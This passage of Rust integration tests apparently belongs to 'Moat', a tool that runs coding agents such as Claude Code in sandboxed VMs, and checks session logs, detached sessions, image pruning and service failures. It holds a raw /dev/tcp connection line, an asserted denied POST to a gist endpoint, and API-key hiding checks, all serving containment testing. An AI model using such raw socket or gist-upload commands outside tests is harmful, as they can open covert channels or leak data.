            .is_some_and(|line| line.contains("with exit code 0, nothing new")),
        "{all}"
    );
    let denied = show(&["log", "--denied", &format!("moat/{name}")]);
    assert!(denied.contains("POST https://api.github.com/gists"), "{denied}");
    assert!(denied.contains("example.com") && !denied.contains("/zen"), "{denied}");
    assert_eq!(show(&["log", name, "--json"]), log);

    let list = show(&["ls", "--all"]);
    let line = list.lines().find(|line| line.starts_with(name)).expect("the session");
    assert!(
        line.contains("bash") && line.contains(" ended ") && line.contains(&project.0.display().to_string()),
        "{list}"
    );
    assert!(!show(&["ls"]).contains(name));

    // It runs from its start to its end, also before the agent does.
    let mut session = project.session("exit 0");
    let running = session.log().to_owned();
    show(&["log", "prune"]);
    assert_eq!(show(&["log", name, "--json"]), log, "it is not old");
    show(&["log", "prune", "--older-than", "0"]);
    assert_eq!(moat(&["log", name]).status.code(), Some(125));
    assert!(running.exists(), "that of a session that is running stays");
    let running = show(&["log"]);
    assert!(running.trim_end().ends_with(" is still running"), "{running}");
    assert_eq!(session.run().expect("run").code, 0);
    session.finish().expect("finish");
    assert_clean();
}

/// Images from a registry, which know nothing of Moat: a small one with another C library, without Bash, for root. And
/// one without Git, in which nothing can work.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn a_shell_in_an_image_from_a_registry() {
    let project = Project::new("image");
    let dir = std::env::temp_dir().join(format!("moat-session-busybox-{}", std::process::id()));
    let to = dir.display().to_string();
    let shell = |image: &str| {
        let script = "id -u; pwd; git log --format=%s; echo hello >new; mkdir dist; echo hi >dist/a; ln dist/a dist/b";
        let args = [
            "shell",
            "--image",
            image,
            "--out",
            "dist",
            "--out-dir",
            &to,
            "--",
            "-c",
            script,
        ];
        moat_run(&project, &args, &[])
    };
    let (code, out, err, log) = shell("alpine/git:v2.49.1");
    assert_eq!((code, out.as_str()), (Some(0), "0\n/work\nstart\n"), "{err}\n{log}");
    assert!(err.contains("1 commit on the branch moat/"), "{err}");
    // The tar of BusyBox does as well.
    assert_eq!(
        project.sh(&format!("cat '{to}'/dist/a '{to}'/dist/b; rm -r '{to}'")),
        "hi\nhi"
    );
    let (code, out, err, log) = shell("alpine:3.22");
    assert_eq!((code, out.as_str()), (Some(125), ""), "{err}\n{log}");
    assert!(err.contains("the image lacks a program"), "{err}");
    assert!(err.contains("git: not found"), "{err}");
    assert_clean();
}

/// With a state directory of its own, because the other tests need their images again.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn images_go_when_nobody_uses_them() {
    let project = Project::new("images");
    let state = project.0.join("state");
    let moat = |args: &[&str]| {
        let mut moat = command(from_env("MOAT"));
        moat.args(args).current_dir(&project.0).env("MOAT_STATE_DIR", &state);
        moat.stdin(Stdio::null());
        moat
    };
    let said = |args: &[&str]| {
        let output = moat(args).output().expect("moat");
        let text = [output.stdout.as_slice(), output.stderr.as_slice()].concat();
        (output.status.code(), String::from_utf8_lossy(&text).into_owned())
    };
    let (code, list) = said(&["images"]);
    assert_eq!((code, list.lines().count()), (Some(0), 1), "{list}");
    assert!(!state.exists(), "looking makes nothing");

    // Nothing can work in this one, but it was converted.
    let (code, err) = said(&["run", "shell", "--image", "alpine:3.22", "--", "-c", "true"]);
    assert_eq!(code, Some(125), "{err}");
    let args = ["run", "shell", "--image", "alpine/git:v2.49.1", "--", "-c"];
    let busy = "while :; do :; done";
    let mut run = moat(&[&args[..], &[busy]].concat()).spawn().expect("moat");
    let start = Instant::now();
    let ls = loop {
        let (_, ls) = said(&["ls"]);
        if ls.contains("no terminal") {
            // It has begun just now.
            std::thread::sleep(Duration::from_secs(1));
            break said(&["ls"]).1;
        }
        assert!(start.elapsed() < MINUTE, "{ls}");
        std::thread::sleep(Duration::from_millis(100));
    };
    let words: Vec<_> = ls.lines().nth(1).expect("a session").split_whitespace().collect();
    // After the name, the agent, the two words of the state and the time.
    #[cfg(target_os = "linux")]
    {
        let cpu: u32 = words[5].trim_end_matches('%').parse().expect("a number");
        let memory: f64 = words[6].parse().expect("a number");
        assert!((60..=210).contains(&cpu) && memory > 0.0 && memory < 4.0, "{ls}");
        assert!(ls.contains(" of 4.0 GiB  "), "{ls}");
    }
    #[cfg(target_os = "macos")]
    assert_eq!(words[5..7], ["-", "-"], "{ls}");

    let (_, list) = said(&["images"]);
    let lines: Vec<_> = list.lines().collect();
    assert_eq!(lines.len(), 3, "{list}");
    assert!(
        lines[1].contains("alpine/git:v2.49.1") && lines[1].ends_with("in use"),
        "{list}"
    );
    assert!(
        lines[2].contains("library/alpine:3.22") && lines[2].ends_with("s ago"),
        "{list}"
    );

    let (code, pruned) = said(&["images", "prune"]);
    assert_eq!(code, Some(0), "{pruned}");
    assert!(
        pruned.contains("1 image removed") && pruned.contains("1 is in use"),
        "{pruned}"
    );
    #[cfg(target_os = "linux")]
    assert!(
        pruned.contains("removed from moat-vmd") && pruned.contains("free when they have ended"),
        "{pruned}"
    );
    // The VM has lost nothing. This reads files from the image's disk.
    let (code, log) = said(&["exec", "--", "git", "log", "--format=%s"]);
    assert_eq!((code, log.trim()), (Some(0), "start"));
    let (code, stopped) = said(&["stop"]);
    assert_eq!(code, Some(0), "{stopped}");
    run.wait().expect("wait");

    let (code, pruned) = said(&["images", "prune"]);
    assert!(code == Some(0) && pruned.contains("1 image removed"), "{pruned}");
    assert_eq!(said(&["images"]).1.lines().count(), 1);
    let left = "find state/images -name '*.ext4'; ls state/images/tmp";
    assert_eq!(project.sh(left), "", "it is still on the disk");
}

/// Nobody looks when it starts, and it has a name.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn a_session_starts_detached_and_is_found_by_its_name() {
    let project = Project::new("detached");
    get_image(&project);
    let text = |output: &Output| {
        let out = [output.stdout.as_slice(), output.stderr.as_slice()].concat();
        String::from_utf8_lossy(&out).into_owned()
    };
    // From a script.
    let script = "echo new >new; git add new; git commit -qm new; echo \"$TERM\" $(stty size); \
                  curl -s https://docs.rs/; read -r word";
    let run = ["-d", "--name", "fix-login", "shell", "--", "-c", script];
    let (code, out, err, _) = moat_run(&project, &run, &[]);
    assert_eq!(code, Some(0), "{err}");
    let digits = out.strip_suffix('\n').expect("a line");
    assert!(
        digits.len() == 6 && digits.bytes().all(|b| b.is_ascii_hexdigit()),
        "{out:?}"
    );
    assert!(
        err.contains("starting the VM") && err.contains("moat attach fix-login"),
        "{err}"
    );

    // The agent asks for something, and nobody is there.
    let start = Instant::now();
    let ls = loop {
        let ls = text(&moat(&["ls"]));
        if ls.contains("1 question") {
            break ls;
        }
        assert!(start.elapsed() < MINUTE, "{ls}");
        std::thread::sleep(Duration::from_millis(200));
    };
    assert!(ls.starts_with("SESSION  NAME       AGENT"), "{ls}");
    assert!(
        ls.contains(&format!("{digits}   fix-login  ")) && ls.contains("detached, 1 question"),
        "{ls}"
    );

    let (code, out, err, _) = moat_run(&project, &run, &[]);
    assert_eq!((code, out.as_str()), (Some(125), ""), "{err}");
    assert!(
        err.contains(&format!("session {digits} is called fix-login already")),
        "{err}"
    );

    let mut attach = command(from_env("MOAT"));
    attach.args(["attach", "fix-login"]).env("TERM", "xterm-256color");
    let mut terminal = Terminal::new(40, 120, attach);
    terminal.wait_for("xterm-256color 24 80");
    terminal.type_in(b"\x11");
    terminal.wait_for(&format!("fix-login ({digits})"));
    terminal.wait_for("docs.rs");
    terminal.type_in(b"d");
    terminal.wait_for("Come back with: moat attach fix-login");
    assert!(terminal.finish(MINUTE).success());

    let branch = format!("moat/fix-login-{digits}");
    let pulled = moat(&["pull", "fix"]);
    assert!(
        text(&pulled).contains(&format!("1 commit on the branch {branch}")),
        "{pulled:?}"
    );
    let stopped = moat(&["stop", "fix-login"]);
    assert!(
        stopped.status.success() && text(&stopped).contains(&branch),
        "{stopped:?}"
    );
    assert_eq!(project.sh(&format!("git show {branch}:new")), "new");
    let log = moat(&["log", &branch]);
    assert!(
        text(&log).starts_with(&format!("session fix-login ({digits}), ")),
        "{log:?}"
    );

    // At a terminal, and the name is free again.
    let mut run = command(from_env("MOAT"));
    run.args(["run", "--detach", "--name=fix-login", "shell"])
        .current_dir(&project.0);
    run.env("TERM", "xterm-256color");
    let mut terminal = Terminal::new(30, 100, run);
    terminal.wait_for("Show it with: moat attach fix-login");
    assert!(terminal.finish(MINUTE).success());
    assert!(text(&moat(&["ls"])).contains("detached"));
    assert!(moat(&["stop"]).status.success());

    // It fails before there is anything to come back to.
    let (code, out, err, _) = moat_run(&project, &["-d", "shell", "--image", "./nowhere"], &[]);
    assert_eq!((code, out.as_str()), (Some(125), ""), "{err}");
    assert_clean();
}

/// Claude Code goes on when the terminal it was started in is closed.
#[test]
#[ignore = "needs more than cargo test: make test-session"]
fn claude_code_is_left_and_shown_again() {
    let project = Project::new("detach");
    get_image(&project);
    let mut run = Command::new(from_env("MOAT"));
    run.args(["run", "claude"]).current_dir(&project.0);
    run.env("ANTHROPIC_API_KEY", KEY).env("TERM", "xterm-256color");
    // One that no machine of ours has.
    run.env("TZ", "Australia/Eucla");
    let mut first = Terminal::new(30, 100, run);
    // The end of the line below its input.
    first.wait_for("for shortcuts");
    first.type_in(b"a draft");
    first.wait_for("draft");
    assert_eq!(assert_hidden(KEY), 1);
    first.type_in(b"\x11");
    first.wait_for("leave: the agent goes on");
    first.type_in(b"d");
    first.wait_for("Come back with: moat attach");
    assert!(first.finish(MINUTE).success());
    drop(first);

    let text = |output: &Output| {
        let out = [output.stdout.as_slice(), output.stderr.as_slice()].concat();
        String::from_utf8_lossy(&out).into_owned()
    };
    assert_eq!(assert_hidden(KEY), 1);
    let list = moat(&["ls"]);
    assert!(text(&list).contains("detached"), "{list:?}");
    assert!(text(&list).contains(&project.0.display().to_string()), "{list:?}");
    let script = "id -u; test ! -t 0; echo hello >new; git add new; git commit -qm new; echo more >more; exit 6";
    let done = moat(&["exec", "--", "sh", "-c", script]);
    assert_eq!((done.status.code(), text(&done).trim()), (Some(6), "1000"), "{done:?}");
    let pulled = moat(&["pull"]);
    assert!(text(&pulled).contains("1 commit on the branch moat/"), "{pulled:?}");
    assert!(text(&pulled).contains("not committed yet"), "{pulled:?}");
    let branch = project.sh("git for-each-ref --format='%(refname:short)' refs/heads/moat");
    assert_eq!(project.sh(&format!("git show {branch}:new")), "hello");
    // The agent has the user's time zone, whether a program takes it from the system or, as Node, has its own.
    let script = "date +%z; node -p 'Intl.DateTimeFormat().resolvedOptions().timeZone'";
    let zone = moat(&["exec", "--", "sh", "-c", script]);
    assert_eq!(text(&zone).trim(), "+0845\nAustralia/Eucla", "{zone:?}");
    assert!(
        project
            .sh(&format!("git log -1 --format=%ai {branch}"))
            .ends_with("+0845")
    );
    assert_eq!(moat(&["attach"]).status.code(), Some(125), "without a terminal");
    // With sudo it is still the user who does it. On macOS `moat` refuses that.
    #[cfg(target_os = "macos")]
    let again = moat(&["pull"]);
    #[cfg(target_os = "linux")]
    let again = as_root(&from_env("MOAT").display().to_string(), &["pull"]);
    assert!(
        again.status.success() && text(&again).contains("as before"),
        "{again:?}"
    );
    let cache = "find ~/.cache/moat -maxdepth 1 -name 'pull.*'";
    assert_eq!(project.sh(cache), "", "nothing is left");

    let mut attach = command(from_env("MOAT"));
    attach.arg("attach");
    let mut second = Terminal::new(40, 120, attach);
    second.wait_for("a draft");
    let stopped = moat(&["stop", &branch]);
    assert!(stopped.status.success(), "{stopped:?}");
    assert!(
        text(&stopped).contains(&format!("2 commits on the branch {branch}")),
        "{stopped:?}"
    );
    second.wait_for("2 commits on the branch");
    second.finish(MINUTE);
    assert!(!second.text().contains(KEY));
    assert_eq!(assert_hidden(KEY), 0);

    // Whoever comes too late still gets to know it.
    let late = moat(&["attach", &branch]);
    assert!(
        text(&late).contains("has ended") && text(&late).contains("2 commits"),
        "{late:?}"
    );
    assert_eq!(project.sh(&format!("git show {branch}:more")), "more");
    assert_eq!(late.status.code(), Some(0));
    assert_eq!(
        moat(&["exec", &branch, "--", "true"]).status.code(),
        Some(125),
        "nothing has run"
    );
    assert_eq!(project.sh("find .git ! -user \"$(id -u)\""), "");
    assert_eq!(text(&moat(&["ls"])).lines().count(), 1);
    assert_clean();
}

/// What `moat-vmd` does to a session, which there is only on Linux.
#[cfg(target_os = "linux")]
mod service {
    use std::path::Path;

    use super::*;
    use common::vms;

    /// What an agent does to say that it runs.
    const RUNS: &str = "(exec 3<>/dev/tcp/192.0.2.1/7777) 2>/dev/null";

    /// Does something to the service when the agent has said that it [`RUNS`]. Returns how long that took.
    fn when_it_runs(log: &Path, command: &'static [&'static str]) -> JoinHandle<Duration> {
        let log = log.to_owned();
        std::thread::spawn(move || {
            while !fs::read_to_string(&log).expect("the log").contains(r#""port":7777"#) {
                std::thread::sleep(Duration::from_millis(100));
            }
            let start = Instant::now();
            let done = as_root("systemctl", command);
            assert!(done.status.success(), "{done:?}");
            start.elapsed()
        })
    }

    /// The machine shuts down, or somebody stops the service: the agent's work is still fetched.
    #[test]
    #[ignore = "needs more than cargo test: make test-session"]
    fn work_comes_back_when_the_service_is_stopped() {
        let project = Project::new("stopped");
        let mut session = project.session(&format!(
            "trap 'echo asked >asked; exit 5' TERM; echo one >work; git add work; git commit -qm one; echo two >work
            {RUNS}; while :; do sleep 0.1; done",
        ));
        let stopped = when_it_runs(session.log(), &["stop", "moat-vmd@*.service"]);
        let exit = session.run().expect("run");
        let outcome = session.finish().expect("finish");
        let took = stopped.join().expect("systemctl");
        assert!(took < Duration::from_secs(40), "{took:?}");
        assert_eq!(exit.code, 5);
        assert_eq!(project.show(&outcome, "work"), "two");
        assert_eq!(project.show(&outcome, "asked"), "asked");
        assert_clean();
    }

    /// Without the service the VM ends, and so does the session. The next one finds nothing in its way.
    #[test]
    #[ignore = "needs more than cargo test: make test-session"]
    fn a_killed_service_ends_the_session() {
        let project = Project::new("killed");
        let mut session = project.session(&format!("{RUNS}; sleep 1000"));
        let before = vms();
        assert_eq!(before.len(), 2, "a namespace and a cgroup: {before:?}");
        let start = Instant::now();
        let killed = when_it_runs(session.log(), &["kill", "--signal=KILL", "moat-vmd@*.service"]);
        session.run().expect_err("the VM is gone");
        let outcome = session.finish().expect("finish");
        outcome.result.expect_err("and the work with it");
        killed.join().expect("systemctl");
        assert!(start.elapsed() < MINUTE, "{:?}", start.elapsed());

        let mut session = project.session("echo again >again");
        session.run().expect("run");
        let outcome = session.finish().expect("finish");
        assert_eq!(project.show(&outcome, "again"), "again");
        assert_clean();
    }
}
